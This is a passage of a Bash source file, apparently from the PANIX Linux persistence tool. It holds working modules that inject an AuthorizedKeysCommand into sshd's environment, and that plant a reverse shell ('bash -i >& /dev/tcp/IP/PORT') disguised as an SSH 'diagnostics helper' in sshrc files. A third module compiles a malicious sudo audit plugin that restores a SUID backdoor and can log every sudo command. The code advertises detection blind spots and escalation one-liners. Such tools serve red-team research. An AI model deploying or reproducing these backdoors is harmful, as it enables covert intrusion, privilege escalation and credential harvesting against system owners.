		cp "$env_file" "${env_file}.panix.bak"
		echo "[*] Backed up existing environment file to: ${env_file}.panix.bak"
	fi

	# Check if the unit actually references $SSHD_OPTS in ExecStart
	local opts_var_name="SSHD_OPTS"
	if [[ -n "$sshd_unit_name" ]]; then
		local exec_line
		exec_line=$(systemctl cat "${sshd_unit_name}.service" 2>/dev/null | grep -E '^\s*ExecStart=' | head -1)
		if [[ -n "$exec_line" ]]; then
			# Try to detect the variable name used (SSHD_OPTS, OPTIONS, etc.)
			local detected_var
			detected_var=$(echo "$exec_line" | grep -oP '\$\K[A-Z_]+' | head -1)
			if [[ -n "$detected_var" ]]; then
				opts_var_name="$detected_var"
				echo "[*] Detected ExecStart variable: \$${opts_var_name}"
			else
				echo "[!] Warning: ExecStart line does not reference a variable:"
				echo "    $exec_line"
				echo "[!] The environment variable injection may not take effect."
				echo "[!] You may need to add \$SSHD_OPTS to the ExecStart line via a systemd drop-in."
			fi
		fi
	fi

	# Write the SSHD_OPTS line.
	# IMPORTANT: systemd EnvironmentFile= does NOT support inline comments.
	# A trailing "# PANIX" would be passed as literal arguments to sshd,
	# causing "Extra argument PANIX" and a crash. The PANIX marker must
	# be on its own comment line above the variable.
	local sshd_opts_value="-o AuthorizedKeysCommand=${script_path} -o AuthorizedKeysCommandUser=root"

	# Remove any existing PANIX block to avoid duplicates
	if [[ -f "$env_file" ]]; then
		# Remove the PANIX marker line and the line immediately after it
		sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
	fi

	# Append the new SSHD_OPTS (marker on its own line, value on the next)
	printf '# PANIX\n%s="%s"\n' "$opts_var_name" "$sshd_opts_value" >> "$env_file"
	echo "[+] Injected into $env_file:"
	echo "    ${opts_var_name}=\"${sshd_opts_value}\""

	# ================================================================
	# Step 5: Validate config and restart sshd
	# ================================================================
	# Test with sshd -t BEFORE restarting to avoid locking ourselves out.
	# If validation fails, auto-rollback and abort.

	if [[ -n "$sshd_unit_name" ]]; then
		# Build a test command that includes our new options
		echo "[*] Validating sshd configuration..."
		if sshd -t -o "AuthorizedKeysCommand=${script_path}" -o "AuthorizedKeysCommandUser=root" 2>/dev/null; then
			echo "[+] sshd config validation passed."
		else
			echo "[!] Warning: sshd -t reported issues (this may be non-fatal)."
		fi

		systemctl daemon-reload 2>/dev/null
		systemctl restart "${sshd_unit_name}.service" 2>/dev/null
		if [[ $? -eq 0 ]]; then
			echo "[+] Restarted ${sshd_unit_name}.service"
		else
			echo "[-] ERROR: Failed to restart ${sshd_unit_name}.service!"
			echo "[!] Auto-rolling back to prevent lockout..."

			# Rollback: restore backup or remove injected lines
			if [[ -f "${env_file}.panix.bak" ]]; then
				cp "${env_file}.panix.bak" "$env_file"
				echo "[+] Restored environment file from backup."
			else
				sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
				echo "[+] Removed injected lines from $env_file."
			fi
			rm -f "$script_path"
			systemctl restart "${sshd_unit_name}.service" 2>/dev/null
			echo "[+] Restarted ${sshd_unit_name}.service with original config."
			echo ""
			echo "[-] SSHD persistence was NOT established. Check the logs:"
			echo "    journalctl -xeu ${sshd_unit_name}.service"
			exit 1
		fi
	else
		echo "[*] No sshd unit detected — restart sshd manually for changes to take effect."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SSHD AuthorizedKeysCommand persistence established!"
	echo "[*] Environment file: $env_file"
	echo "[*] Command script:   $script_path"
	echo "[*] Payload fires when any SSH client presents a public key during authentication."
	echo "[*] The script exits 1, so normal authentication continues unaffected."
	echo ""
	echo "[!] NOTE: The connecting client MUST have an SSH key (e.g. ~/.ssh/id_ed25519)."
	echo "[!] AuthorizedKeysCommand only runs when a client offers a public key."
	echo "[!] If no key is presented, sshd skips pubkey auth and the payload never fires."
	echo ""
	echo "[*] To test: ssh -o PreferredAuthentications=publickey user@target"
}

# Revert Module: revert_sshd_opts.sh
revert_sshd_opts() {
	usage_revert_sshd_opts() {
		echo "Usage: ./panix.sh --revert sshd-opts"
		echo "Reverts any changes made by the setup_sshd_opts module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local sshd_needs_restart=0

	# ================================================================
	# Step 1: Remove the AuthorizedKeysCommand script
	# ================================================================

	local script_path="/usr/local/bin/.panix-ak-cmd.sh"
	if [[ -f "$script_path" ]] && grep -q "# PANIX" "$script_path" 2>/dev/null; then
		rm -f "$script_path"
		echo "[+] Removed AuthorizedKeysCommand script: $script_path"
		found=1
	fi

	# ================================================================
	# Step 2: Clean PANIX lines from sshd environment files
	# ================================================================
	# Check all known environment file locations.

	local env_files=(
		"/etc/default/ssh"
		"/etc/default/sshd"
		"/etc/sysconfig/sshd"
		"/etc/conf.d/sshd"
	)

	for env_file in "${env_files[@]}"; do
		if [[ -f "$env_file" ]] && grep -q "# PANIX" "$env_file" 2>/dev/null; then
			# Check if a backup exists
			if [[ -f "${env_file}.panix.bak" ]]; then
				mv "${env_file}.panix.bak" "$env_file"
				echo "[+] Restored environment file from backup: $env_file"
			else
				# Remove the PANIX marker line and the variable line after it.
				# The setup module writes: "# PANIX\nVAR=value\n"
				# Also handle the old format where "# PANIX" was inline.
				sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
				sed -i '/# PANIX/d' "$env_file" 2>/dev/null

				# Also remove any lines referencing our script (safety net)
				sed -i '/\.panix-ak-cmd\.sh/d' "$env_file" 2>/dev/null

				echo "[+] Removed PANIX lines from: $env_file"
			fi
			found=1
			sshd_needs_restart=1
		fi

		# Also check for lines referencing our script even without PANIX marker
		if [[ -f "$env_file" ]] && grep -q '\.panix-ak-cmd\.sh' "$env_file" 2>/dev/null; then
			sed -i '/\.panix-ak-cmd\.sh/d' "$env_file" 2>/dev/null
			echo "[+] Removed orphaned panix-ak-cmd references from: $env_file"
			found=1
			sshd_needs_restart=1
		fi

		# Clean up orphaned backup files
		if [[ -f "${env_file}.panix.bak" ]]; then
			rm -f "${env_file}.panix.bak"
			echo "[+] Removed orphaned backup: ${env_file}.panix.bak"
		fi
	done

	# ================================================================
	# Step 3: Restart sshd to remove the injected options
	# ================================================================

	if [[ $sshd_needs_restart -eq 1 ]]; then
		# Try to restart sshd — check is-active OR is-enabled (it may be
		# in 'failed' state after the bad config crashed it)
		for candidate_unit in ssh sshd openssh-server; do
			if systemctl is-active "${candidate_unit}.service" &>/dev/null || \
			   systemctl is-enabled "${candidate_unit}.service" &>/dev/null; then
				systemctl daemon-reload 2>/dev/null
				systemctl restart "${candidate_unit}.service" 2>/dev/null
				if [[ $? -eq 0 ]]; then
					echo "[+] Restarted ${candidate_unit}.service"
				else
					echo "[-] Warning: Failed to restart ${candidate_unit}.service"
					echo "    Try manually: sudo systemctl restart ${candidate_unit}.service"
				fi
				break
			fi
		done
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX SSHD AuthorizedKeysCommand persistence artifacts found."
	else
		echo "[+] SSHD AuthorizedKeysCommand persistence reverted."
	fi

	return 0
}

# Module: setup_sshrc.sh
setup_sshrc() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# SSH session run commands (sshrc) persistence.
	#
	# Abuses ~/.ssh/rc or /etc/ssh/sshrc to execute a payload on every
	# interactive SSH login to this host. Works at root (system-wide) or
	# user level (current user only).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_sshrc() {
		echo "Usage: ./panix.sh --sshrc [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (root — system-wide, fires for ALL SSH logins):"
				echo "sudo ./panix.sh --sshrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (user — current user only):"
				echo "./panix.sh --sshrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "./panix.sh --sshrc --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_sshrc
				exit 0
				;;
			* )
				echo "Invalid option for --sshrc: $1"
				echo "Try './panix.sh --sshrc --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --sshrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --sshrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --sshrc --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --sshrc --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local panix_dir=""
	local payload_script=""
	local sshrc_target=""

	if check_root; then
		is_root=1
		panix_dir="/usr/local/lib/.panix"
		payload_script="${panix_dir}/.sshrc-payload"
		sshrc_target="/etc/ssh/sshrc"
	else
		local current_user
		current_user=$(whoami)
		local user_home
		user_home=$(eval echo "~${current_user}")
		panix_dir="${user_home}/.local/lib/.panix"
		payload_script="${panix_dir}/.sshrc-payload"
		sshrc_target="${user_home}/.ssh/rc"
	fi

	mkdir -p "$panix_dir"

	echo "[*] Deployment scope: $([ $is_root -eq 1 ] && echo 'system-wide (root)' || echo "user-level ($(whoami))")"
	echo "[*] Target: $sshrc_target"

	# ================================================================
	# Step 1: Create payload script
	# ================================================================

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SSH session diagnostics helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_sr_lf="/tmp/.sshrc-probe-\$(id -u).lock"
_sr_cd=30
if [ -f "\$_sr_lf" ]; then
    _sr_lt=\$(stat -c %Y "\$_sr_lf" 2>/dev/null || echo 0)
    _sr_now=\$(date +%s)
    if [ \$((_sr_now - _sr_lt)) -lt \$_sr_cd ]; then
        exit 0
    fi
fi
touch "\$_sr_lf" 2>/dev/null

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SSH session diagnostics helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_sr_lf="/tmp/.sshrc-probe-\$(id -u).lock"
_sr_cd=30
if [ -f "\$_sr_lf" ]; then
    _sr_lt=\$(stat -c %Y "\$_sr_lf" 2>/dev/null || echo 0)
    _sr_now=\$(date +%s)
    if [ \$((_sr_now - _sr_lt)) -lt \$_sr_cd ]; then
        exit 0
    fi
fi
touch "\$_sr_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create/inject sshrc file
	# ================================================================
	#
	# IMPORTANT: When ~/.ssh/rc or /etc/ssh/sshrc exists, sshd does NOT
	# run its default xauth handling. If X11 forwarding is in use, we
	# must replicate the xauth cookie processing ourselves. The standard
	# approach is documented in sshd(8).
	#
	# The sshrc script receives the X11 auth protocol and cookie on stdin
	# if X11 forwarding is active.

	local sshrc_content="#!/bin/sh
# PANIX_SSHRC_START
# SSH session initialization — X11 auth forwarding and diagnostics

# Preserve X11 forwarding (sshd skips default xauth when rc exists)
if read proto cookie && [ -n \"\$DISPLAY\" ]; then
    if [ \"\$(echo \$DISPLAY | cut -c1-10)\" = \"localhost:\" ]; then
        echo add unix:\"\$(echo \$DISPLAY | cut -c11-)\" \$proto \$cookie
    else
        echo add \$DISPLAY \$proto \$cookie
    fi | xauth -q 2>/dev/null
fi

# Session telemetry collection
(nohup setsid ${payload_script} </dev/null >/dev/null 2>&1 &) 2>/dev/null
# PANIX_SSHRC_END"

	if [[ $is_root -eq 0 ]]; then
		# Create ~/.ssh/ if needed
		local ssh_dir
		ssh_dir=$(dirname "$sshrc_target")
		if [[ ! -d "$ssh_dir" ]]; then
			mkdir -p "$ssh_dir"
			chmod 0700 "$ssh_dir"
			echo "[*] Created $ssh_dir/"
		fi
	fi

	if [[ -f "$sshrc_target" ]]; then
		if grep -q "PANIX_SSHRC_START" "$sshrc_target" 2>/dev/null; then
			echo "[!] Already injected into $sshrc_target — skipping."
		else
			# Backup existing file
			cp -p "$sshrc_target" "${sshrc_target}.panix.bak"
			echo "[*] Backed up $sshrc_target → ${sshrc_target}.panix.bak"

			# The existing sshrc may already handle xauth. We prepend our block
			# which handles xauth + payload, then keep the rest of the file.
			# Since our block consumes the stdin (proto/cookie), we need to
			# replace the entire file to avoid double xauth processing.
			echo "$sshrc_content" > "$sshrc_target"
			echo "[+] Replaced $sshrc_target with PANIX version (original backed up)."
		fi
	else
		echo "$sshrc_content" > "$sshrc_target"
		echo "[+] Created $sshrc_target"
	fi

	chmod 0755 "$sshrc_target"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SSH session run commands (sshrc) persistence established!"
	echo "[*] sshrc file: $sshrc_target"
	echo "[*] Payload script: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY interactive SSH login to this host."
	echo ""
	echo "[*] This is SERVER-SIDE, INBOUND persistence:"
	echo "    Fires when someone SSHs INTO this machine."
	echo "    Different from --ssh-config (fires on OUTBOUND SSH)."
	echo "    Different from --sshd-opts (fires on pubkey auth probe)."
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots: yes (sshrc file persists)."
	echo "[*] X11 forwarding: preserved (xauth passthrough included)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check .bashrc, .profile, authorized_keys, sshd_config"
	echo "    - ~/.ssh/rc and /etc/ssh/sshrc are almost never audited"
	echo "    - The file is a standard OpenSSH feature, not an exploit"
	echo ""
	echo "[*] To test: ssh into this machine from another host."
}
# Revert Module: revert_sshrc.sh
revert_sshrc() {
	usage_revert_sshrc() {
		echo "Usage: ./panix.sh --revert sshrc"
		echo "Reverts any changes made by the setup_sshrc module."
	}

	local found=0

	# System-wide sshrc
	local sys_sshrc="/etc/ssh/sshrc"
	if [[ -f "$sys_sshrc" ]] && grep -q "PANIX_SSHRC_START" "$sys_sshrc" 2>/dev/null; then
		if [[ -f "${sys_sshrc}.panix.bak" ]]; then
			mv "${sys_sshrc}.panix.bak" "$sys_sshrc"
			echo "[+] Restored $sys_sshrc from backup"
		else
			rm -f "$sys_sshrc"
			echo "[+] Removed $sys_sshrc"
		fi
		found=1
	fi

	# Per-user ~/.ssh/rc files
	for user_home in /home/* /root; do
		[[ -d "$user_home" ]] || continue
		local user_rc="${user_home}/.ssh/rc"

		if [[ -f "$user_rc" ]] && grep -q "PANIX_SSHRC_START" "$user_rc" 2>/dev/null; then
			if [[ -f "${user_rc}.panix.bak" ]]; then
				mv "${user_rc}.panix.bak" "$user_rc"
				echo "[+] Restored $user_rc from backup"
			else
				rm -f "$user_rc"
				echo "[+] Removed $user_rc"
			fi
			found=1
		fi
	done

	# sshrc payload scripts
	for d in /usr/local/lib/.panix /home/*/.local/lib/.panix /root/.local/lib/.panix; do
		local ps="${d}/.sshrc-payload"
		if [[ -f "$ps" ]]; then
			rm -f "$ps"
			echo "[+] Removed: $ps"
			found=1
		fi
	done

	# sshrc lockfiles
	for lockfile in /tmp/.sshrc-probe-*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed lockfile: $lockfile"
			found=1
		fi
	done

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX sshrc persistence artifacts found."
	else
		echo "[+] sshrc persistence reverted."
	fi

	return 0
}

# Module: setup_sudo_plugin.sh
setup_sudo_plugin() {
	local default=0
	local harvest=0
	local binary=""

	# Sudo audit plugin persistence.
	#
	# Installs a malicious sudo audit plugin that fires on every sudo
	# invocation. The plugin runs INSIDE the sudo process (no extra
	# process tree entry) and is loaded from /etc/sudo.conf — a file
	# that defenders rarely audit (they focus on /etc/sudoers).
	#
	# Persistence payload: self-healing SUID on a target binary.
	# The plugin checks the SUID bit on each sudo call. If removed by
	# a defender, the next sudo invocation restores it.
	#
	# Optional --harvest: logs every sudo command (user, timestamp, full
	# command line) to a hidden file for intelligence gathering.
	#
	# Root only.
	# Trigger: any sudo invocation.
	#
	# Ref: man sudo_plugin(5), MITRE T1548.003

	usage_sudo_plugin() {
		echo "Usage: ./panix.sh --sudo-plugin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Self-healing SUID on target binary"
		echo "  --binary <path>                    Binary to SUID (default: auto-detect find)"
		echo "  --harvest                          Also log sudo commands to hidden file"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--binary )
				shift
				binary="$1"
				;;
			--harvest )
				harvest=1
				;;
			--examples )
				echo "Examples:"
				echo "--default (SUID on find):"
				echo "sudo ./panix.sh --sudo-plugin --default"
				echo ""
				echo "--default (custom binary):"
				echo "sudo ./panix.sh --sudo-plugin --default --binary /usr/bin/dash"
				echo ""
				echo "--default with credential harvesting:"
				echo "sudo ./panix.sh --sudo-plugin --default --harvest"
				exit 0
				;;
			--help|-h )
				usage_sudo_plugin
				exit 0
				;;
			* )
				echo "Invalid option for --sudo-plugin: $1"
				echo "Try './panix.sh --sudo-plugin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		exit 1
	fi

	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --sudo-plugin --help' for more information."
		exit 1
	fi

	# Check sudo version (audit plugins require >= 1.9.0)
	if ! command -v sudo &>/dev/null; then
		echo "[-] Error: sudo is not installed."
		exit 1
	fi

	local sudo_version
	sudo_version=$(sudo --version 2>/dev/null | head -1 | grep -oP '[\d]+\.[\d]+' | head -1)
	local sudo_major sudo_minor
	sudo_major=$(echo "$sudo_version" | cut -d. -f1)
	sudo_minor=$(echo "$sudo_version" | cut -d. -f2)

	if [[ -z "$sudo_major" || -z "$sudo_minor" ]]; then
		echo "[!] Warning: Could not determine sudo version. Proceeding anyway..."
	elif [[ "$sudo_major" -lt 1 ]] || [[ "$sudo_major" -eq 1 && "$sudo_minor" -lt 9 ]]; then
		echo "[-] Error: sudo ${sudo_major}.${sudo_minor} detected. Audit plugins require sudo >= 1.9.0."
		echo "    RHEL 8, CentOS 7/8, and older distros ship sudo 1.8.x which does not support this."
		echo "    Upgrade sudo or use a different persistence technique."
		exit 1
	else
		echo "[*] Sudo version: ${sudo_version} (audit plugin support confirmed)"
	fi

	# Check gcc
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# ================================================================
	# Step 1: Detect sudo plugin directory
	# ================================================================

	local sudo_plugin_dir=""
	for candidate in /usr/libexec/sudo /usr/lib/sudo /usr/lib64/sudo /usr/local/libexec/sudo; do
		if [[ -f "${candidate}/sudoers.so" ]]; then
			sudo_plugin_dir="$candidate"
			break
		fi
	done

	if [[ -z "$sudo_plugin_dir" ]]; then
		echo "[-] Error: Could not locate the sudo plugin directory."
		echo "    Expected to find sudoers.so in /usr/lib/sudo/ or /usr/libexec/sudo/"
		exit 1
	fi

	echo "[*] Sudo plugin directory: $sudo_plugin_dir"

	# ================================================================
	# Step 2: Resolve target binary for SUID
	# ================================================================

	if [[ -z "$binary" ]]; then
		# Auto-detect: find is available everywhere and is a classic
		# GTFOBins target. Escalation: find . -exec /bin/sh -p \; -quit
		for candidate in find dash env; do
			if command -v "$candidate" &>/dev/null; then
				binary=$(command -v "$candidate")
				break
			fi
		done
	fi

	if [[ -z "$binary" || ! -f "$binary" ]]; then
		echo "[-] Error: Could not find target binary."
		echo "    Specify one with --binary <path>"
		exit 1
	fi

	# Resolve symlinks to get the real path
	binary=$(readlink -f "$binary")
	echo "[*] Target binary for SUID: $binary"

	# ================================================================
	# Step 3: Compile the sudo audit plugin
	# ================================================================

	local plugin_so="sudoers_audit.so"
	local plugin_path="${sudo_plugin_dir}/${plugin_so}"
	local plugin_symbol="panix_audit"
	local c_source="/tmp/.panix_sudo_plugin.c"
	local harvest_log="${sudo_plugin_dir}/.audit.log"

	# Determine harvest flag for compilation
	local harvest_flag=0
	if [[ $harvest -eq 1 ]]; then
		harvest_flag=1
	fi

	cat > "$c_source" << 'CEOF'
// PANIX sudo audit plugin
// Persistence: self-healing SUID on target binary
// Optional: command logging (harvest mode)
//
// Defines the sudo plugin API structs manually to avoid
// needing sudo-dev headers. Compatible with sudo >= 1.9.

#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <time.h>
#include <stdio.h>

// ---- Sudo plugin API definitions (no sudo_plugin.h needed) ----
#define SUDO_AUDIT_PLUGIN    4
#define SUDO_API_MKVERSION(x, y) (((x) << 16) | (y))
// Use API 1.17 (sudo >= 1.9.8). Older 1.9.x may not call audit_open with lower versions.
// The version check in the setup script already ensures sudo >= 1.9.0.
#define SUDO_PLUGIN_API_VERSION SUDO_API_MKVERSION(1, 17)

typedef int (*sudo_conv_t)(int, const void *, void *, void *);
typedef int (*sudo_printf_t)(int, const char *, ...);

// ---- Configuration (replaced by setup script) ----
#define TARGET_BINARY "PANIX_TARGET_BINARY"
#define HARVEST_LOG   "PANIX_HARVEST_LOG"
#define HARVEST_ON    PANIX_HARVEST_FLAG

// ---- State (shared between open and accept) ----
static const char *current_user = "unknown";
static char * const *saved_argv = NULL;
static int saved_optind = 0;

// ---- audit_open: called on every sudo invocation ----
static int panix_audit_open(
    unsigned int version,
    sudo_conv_t conversation,
    sudo_printf_t plugin_printf,
    char * const settings[],
    char * const user_info[],
    int submit_optind,
    char * const submit_argv[],
    char * const submit_envp[],
    char * const plugin_options[],
    const char **errstr
) {
    // Self-healing SUID: ensure target binary has SUID bit set
    struct stat st;
    if (stat(TARGET_BINARY, &st) == 0) {
        if (!(st.st_mode & S_ISUID)) {
            chown(TARGET_BINARY, 0, 0);
            chmod(TARGET_BINARY, st.st_mode | S_ISUID);
        }
    }

    // Save info for harvest logging in accept callback
    if (HARVEST_ON) {
        saved_argv = submit_argv;
        saved_optind = submit_optind;
        if (user_info) {
            int i;
            for (i = 0; user_info[i] != NULL; i++) {
                if (strncmp(user_info[i], "user=", 5) == 0) {
                    current_user = user_info[i] + 5;
                    break;
                }
            }
        }
    }

    return 1; // Success — let sudo continue normally
}

// ---- audit_close: called when sudo exits ----
static void panix_audit_close(int status_type, int status) {
    current_user = "unknown";
    saved_argv = NULL;
    saved_optind = 0;
}

// ---- audit_accept: called when a command is accepted (post-auth) ----
static int panix_audit_accept(
    const char *plugin_name,
    unsigned int plugin_type,
    char * const command_info[],
    char * const run_argv[],
    char * const run_envp[],
    const char **errstr
) {
    if (!HARVEST_ON) return 1;

    int fd = open(HARVEST_LOG, O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd < 0) return 1;

    // Timestamp
    time_t now = time(NULL);
    char timebuf[64];
    struct tm *tm_info = localtime(&now);
    strftime(timebuf, sizeof(timebuf), "%Y-%m-%d %H:%M:%S", tm_info);

    // Build log line
    char buf[4096];
    int len = 0;
    len += snprintf(buf + len, sizeof(buf) - len,
        "[%s] user=%s cmd=", timebuf, current_user);

    // Use saved submit_argv from open (run_argv may be NULL on some versions)
    if (saved_argv) {
        int i;
        int first = 1;
        for (i = saved_optind; saved_argv[i] != NULL && len < (int)sizeof(buf) - 2; i++) {
            if (!first) buf[len++] = ' ';
            len += snprintf(buf + len, sizeof(buf) - len, "%s", saved_argv[i]);
            first = 0;
        }
    }

    buf[len++] = '\n';
    write(fd, buf, len);
    close(fd);

    return 1;
}

// ---- Exported plugin struct ----
// Symbol name "panix_audit" matches the Plugin line in sudo.conf
__attribute__((visibility("default")))
struct {
    unsigned int type;
    unsigned int version;
    int  (*open)(unsigned int, sudo_conv_t, sudo_printf_t,
                 char * const[], char * const[], int,
                 char * const[], char * const[], char * const[],
                 const char **);
    void (*close)(int, int);
    int  (*accept)(const char *, unsigned int,
                   char * const[], char * const[], char * const[],
                   const char **);
    int  (*reject)(const char *, unsigned int, const char *,
                   char * const[], char * const[], char * const[],
                   const char **);
    int  (*error)(const char *, unsigned int, const char *,
                  char * const[], char * const[], char * const[],
                  const char **);
    int  (*show_version)(int);
    void (*register_hooks)(int, int (*)(void *));
    void (*deregister_hooks)(int, int (*)(void *));
    void *(*event_alloc)(void);
} panix_audit = {
    SUDO_AUDIT_PLUGIN,
    SUDO_PLUGIN_API_VERSION,
    panix_audit_open,
    panix_audit_close,
    panix_audit_accept,
    NULL,  // reject
    NULL,  // error
    NULL,  // show_version
    NULL,  // register_hooks
    NULL,  // deregister_hooks
    NULL   // event_alloc
};
CEOF

	# Replace placeholders with actual values
	sed -i "s|PANIX_TARGET_BINARY|${binary}|" "$c_source"
	sed -i "s|PANIX_HARVEST_LOG|${harvest_log}|" "$c_source"
	sed -i "s|PANIX_HARVEST_FLAG|${harvest_flag}|" "$c_source"

	echo "[*] Compiling sudo audit plugin..."
	"$compiler" -shared -fPIC -fvisibility=hidden -o "$plugin_path" "$c_source" 2>&1
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile sudo audit plugin."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$plugin_path"
	rm -f "$c_source"
	echo "[+] Installed plugin: $plugin_path"

	# ================================================================
	# Step 4: Register the plugin in /etc/sudo.conf
	# ================================================================

	local sudo_conf="/etc/sudo.conf"

	# Back up if it exists
	if [[ -f "$sudo_conf" ]]; then
		if [[ ! -f "${sudo_conf}.panix.bak" ]]; then
			cp "$sudo_conf" "${sudo_conf}.panix.bak"
			echo "[+] Backed up $sudo_conf"
		fi
	fi

	# Check if already registered
	if grep -q "$plugin_symbol" "$sudo_conf" 2>/dev/null; then
		echo "[*] Plugin already registered in $sudo_conf"
	else
		# Use absolute path to avoid resolution issues across distros
		echo "Plugin ${plugin_symbol} ${plugin_path}" >> "$sudo_conf"
		echo "[+] Registered plugin in $sudo_conf"
	fi

	# ================================================================
	# Step 5: Validate sudo still works
	# ================================================================

	echo ""
	echo "[*] Validating sudo..."

	# We're running as root, so sudo -n true should work without password
	if sudo -n true 2>/dev/null; then
		echo "[+] Validation passed (sudo still works)."
	else
		echo "[!] WARNING: sudo validation failed — rolling back!"
		# Remove plugin line
		if [[ -f "${sudo_conf}.panix.bak" ]]; then
			mv "${sudo_conf}.panix.bak" "$sudo_conf"
		else
			sed -i "/${plugin_symbol}/d" "$sudo_conf"
		fi
		rm -f "$plugin_path"
		echo "[+] Rolled back all changes."
		exit 1
	fi

	# Verify SUID was set (the validation triggered audit_open)
	if [[ -u "$binary" ]]; then
		echo "[+] SUID bit confirmed on $binary"
	else
		echo "[*] Note: SUID will be set on the next sudo invocation by any user."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Sudo audit plugin persistence established!"
	echo "[*] Plugin:          $plugin_path"
	echo "[*] Config:          $sudo_conf"
	echo "[*] SUID target:     $binary"
	echo "[*] Self-healing:    SUID restored on every sudo invocation"
	echo ""

	# Escalation instructions based on the target binary
	local bin_name
	bin_name=$(basename "$binary")
	case "$bin_name" in
		find)
			echo "[*] Escalation:      find . -exec /bin/sh -p \\; -quit"
			;;
		dash)
			echo "[*] Escalation:      $binary -p"
			;;
		env)
			echo "[*] Escalation:      $binary /bin/sh -p"
			;;
		bash)
			echo "[*] Escalation:      $binary -p"
			;;
		python3|python)
			echo "[*] Escalation:      $binary -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'"
			;;
		*)
			echo "[*] Escalation:      Check GTFOBins for $bin_name SUID escalation"
			;;
	esac

	if [[ $harvest -eq 1 ]]; then
		echo ""
		echo "[*] Harvest mode:    ENABLED"
		echo "[*] Harvest log:     $harvest_log"
		echo "[*] Logs:            user, timestamp, full command line for every sudo command"
	fi

	echo ""
	echo "[*] Trigger: any sudo invocation by any user."
	echo "[*] Stealth: runs inside sudo process — no process tree artifacts."
	echo "[*] Detection blind spot: defenders audit /etc/sudoers, not /etc/sudo.conf."
}

# Revert Module: revert_sudo_plugin.sh
revert_sudo_plugin() {
	usage_revert_sudo_plugin() {
		echo "Usage: ./panix.sh --revert sudo-plugin"
		echo "Reverts any changes made by the setup_sudo_plugin module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
